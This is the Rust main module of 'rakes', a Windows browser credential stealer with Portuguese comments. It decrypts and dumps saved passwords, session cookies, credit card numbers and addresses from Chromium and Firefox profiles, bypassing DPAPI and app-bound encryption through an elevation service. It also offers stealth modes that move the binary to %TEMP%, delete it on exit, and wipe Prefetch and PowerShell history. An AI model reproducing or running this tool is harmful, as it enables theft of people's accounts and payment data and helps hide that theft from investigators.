mod asn1;
mod browsers;
mod cookies;
mod crypto;
mod db;
mod elevator;
mod firefox;
mod stealth;
mod ui;
mod webdata;

use std::path::PathBuf;

use anyhow::{anyhow, bail, Result};
use base64::Engine;
use clap::Parser;

use crate::browsers::Profile;

#[derive(Parser, Clone)]
#[command(
    name = "rakes",
    version,
    about = "Extrai credenciais, cookies e dados de preenchimento de navegadores no Windows"
)]
pub struct Cli {
    /// Diretório "User Data" de um perfil copiado de outra máquina
    #[arg(long)]
    pub user_data: Option<PathBuf>,

    /// Chave AES-256 em base64 (pula o DPAPI)
    #[arg(long)]
    pub key: Option<String>,

    /// Só Firefox (NSS), ignorando navegadores Chromium
    #[arg(long)]
    pub firefox: bool,

    /// Exporta cookies em vez de credenciais
    #[arg(long)]
    pub cookies: bool,

    /// Filtra cookies por trecho do domínio
    #[arg(long)]
    pub domain: Option<String>,

    /// Grava os cookies em formato Netscape no caminho informado
    #[arg(long)]
    pub out: Option<PathBuf>,

    /// Dump de Web Data (cartões e endereços)
    #[arg(long)]
    pub webdata: bool,

    /// Mostra o número completo do cartão
    #[arg(long)]
    pub full: bool,

    /// Abre a interface no terminal
    #[arg(long)]
    pub tui: bool,

    /// Realoca para %TEMP% e apaga o binário ao sair
    #[arg(long)]
    pub stealth: bool,

    /// Limpeza profunda: Prefetch e histórico do PowerShell
    #[arg(long)]
    pub stealth_deep: bool,

    /// Caminho do binário original (uso interno)
    #[arg(long)]
    pub stealth_origin: Option<PathBuf>,

    /// Marca de execução já realocada (uso interno)
    #[arg(long)]
    pub stealth_child: bool,

    /// Senha mestra do Firefox (vazio se não houver)
    #[arg(long)]
    pub master_password: Option<String>,

    /// Não tentar o serviço de elevação (desliga v20)
    #[arg(long)]
    pub no_elevated: bool,

    /// Inclui registros ilegíveis
    #[arg(long)]
    pub all: bool,

    /// Saída JSON
    #[arg(long)]
    pub json: bool,

    /// Saída CSV
    #[arg(long)]
    pub csv: bool,
}

struct Found {
    browser: String,
    profile: String,
    origin: String,
    username: String,
    password: String,
    last_used: Option<i64>,
}

fn epoch(us: Option<i64>) -> String {
    us.filter(|v| *v > 0)
        .and_then(|v| chrono::DateTime::from_timestamp(v / 1_000_000 - 11_644_473_600, 0))
        .map(|d| d.format("%Y-%m-%d").to_string())
        .unwrap_or_else(|| "-".into())
}

pub fn forced_key(cli: &Cli) -> Result<Option<[u8; 32]>> {
    match &cli.key {
        Some(k) => {
            let raw = base64::engine::general_purpose::STANDARD.decode(k)?;
            Ok(Some(
                raw.try_into()
                    .map_err(|_| anyhow!("--key precisa de exatamente 32 bytes em base64"))?,
            ))
        }
        None => Ok(None),
    }
}

fn collect_firefox(cli: &Cli) -> Result<Vec<Found>> {
    let master = cli.master_password.clone().unwrap_or_default();
    Ok(firefox::dump(&master, cli.all)?
        .into_iter()
        .map(|h| Found {
            browser: "Firefox".into(),
            profile: h.profile,
            origin: h.host,
            username: h.username,
            password: h.password,
            last_used: None,
        })
        .collect())
}

fn collect_chromium(cli: &Cli, forced: Option<[u8; 32]>) -> Result<Vec<Found>> {
    let profiles: Vec<Profile> = match &cli.user_data {
        Some(dir) => {
            if !dir.exists() {
                bail!("{} não existe", dir.display());
            }
            browsers::from_user_data(dir.clone())
        }
        None => browsers::discover()?,
    };

    if profiles.is_empty() {
        bail!("nenhum perfil de navegador encontrado");
    }

    let mut found: Vec<Found> = Vec::new();

    for p in &profiles {
        eprintln!("[*] {}", p.browser);

        let key = match forced {
            Some(k) => k,
            None => match crypto::key_from_local_state(&p.user_data.join("Local State")) {
                Ok(k) => k,
                Err(e) => {
                    eprintln!("    chave: {e}");
                    continue;
                }
            },
        };

        let tmp = stealth::scratch()?;
        let copied = match db::copy_login_db(&p.dir, tmp.path()) {
            Ok(c) => c,
            Err(e) => {
                eprintln!("    login data: {e}");
                continue;
            }
        };

        for r in db::rows(&copied)? {
            if r.blob.is_empty() {
                continue;
            }

            let password =
                match crypto::decrypt_blob(&r.blob, &key, p.clsid.as_ref(), !cli.no_elevated) {
                    Ok(plain) => plain,
                    Err(e) => {
                        if cli.all {
                            format!("<{e}>")
                        } else {
                            continue;
                        }
                    }
                };

            let profile = p
                .dir
                .file_name()
                .map(|n| n.to_string_lossy().to_string())
                .unwrap_or_default();

            found.push(Found {
                browser: p.browser.to_string(),
                profile,
                origin: r.origin,
                username: r.username,
                password,
                last_used: r.last_used,
            });
        }
    }
    Ok(found)
}

fn run(cli: Cli) -> Result<()> {
    let forced = forced_key(&cli)?;

    if cli.cookies {
        return cookies::run(
            cli.user_data.as_ref(),
            forced.as_ref(),
            cli.no_elevated,
            cli.all,
            cli.domain.as_deref(),
            cli.out.as_ref(),
            cli.json,
        );
    }

    if cli.webdata {
        return webdata::run(
            cli.user_data.as_ref(),
            forced.as_ref(),
            cli.no_elevated,
            cli.all,
            cli.full,
            cli.json,
        );
    }

    let found = if cli.firefox {
        collect_firefox(&cli)?
    } else {
        collect_chromium(&cli, forced)?
    };

    if cli.json {
        let arr: Vec<_> = found
            .iter()
            .map(|f| {
                serde_json::json!({
                    "browser": f.browser,
                    "profile": f.profile,
                    "origin": f.origin,
                    "username": f.username,
                    "password": f.password,
                    "last_used": f.last_used,
                })
            })
            .collect();
        println!("{}", serde_json::to_string_pretty(&arr)?);
        return Ok(());
    }

    if cli.csv {
        println!("browser,profile,origin,username,password,last_used");
        for f in &found {
            println!(
                "\"{}\",\"{}\",\"{}\",\"{}\",\"{}\",{}",
                f.browser,
                f.profile,
                f.origin,
                f.username,
                f.password,
                epoch(f.last_used)
            );
        }
        return Ok(());
    }

    if found.is_empty() {
        eprintln!("[-] nenhuma credencial legível (tente --all)");
        return Ok(());
    }

    let w = found
        .iter()
        .map(|f| f.origin.len())
        .max()
        .unwrap_or(6)
        .clamp(6, 34);

    println!(
        "{:<10} {:<9} {:<w$} {:<22} {}",
        "NAVEGADOR", "PERFIL", "ORIGEM", "USUARIO", "SENHA", w = w
    );

    for f in &found {
        println!(
            "{:<10} {:<9} {:<w$} {:<22} {}",
            f.browser, f.profile, f.origin, f.username, f.password, w = w
        );
    }

    eprintln!("[+] {} credencial(is)", found.len());
    Ok(())
}

fn main() -> Result<()> {
    let cli = Cli::parse();

    if cli.stealth && !cli.stealth_child {
        stealth::relocate(cli.stealth_deep)?;
        return Ok(());
    }

    if cli.tui {
        let result = ui::run(cli.clone());

        if let Some(origin) = cli.stealth_origin.clone() {
            if let Err(e) = stealth::cleanup(&origin, cli.stealth_deep) {
                eprintln!("[!] limpeza: {e}");
            }
        }
        return result;
    }

    let result = run(cli.clone());

    if let Some(origin) = cli.stealth_origin.clone() {
        if let Err(e) = stealth::cleanup(&origin, cli.stealth_deep) {
            eprintln!("[!] limpeza: {e}");
        }
    }

    result
}

#[cfg(test)]
mod tests {
    use super::epoch;

    #[test]
    fn data_vazia_vira_traco() {
        assert_eq!(epoch(None), "-");
        assert_eq!(epoch(Some(0)), "-");
    }

    #[test]
    fn data_valida_formata() {
        assert_eq!(epoch(Some(13_411_699_200_000_000)), "2026-01-01");
    }
}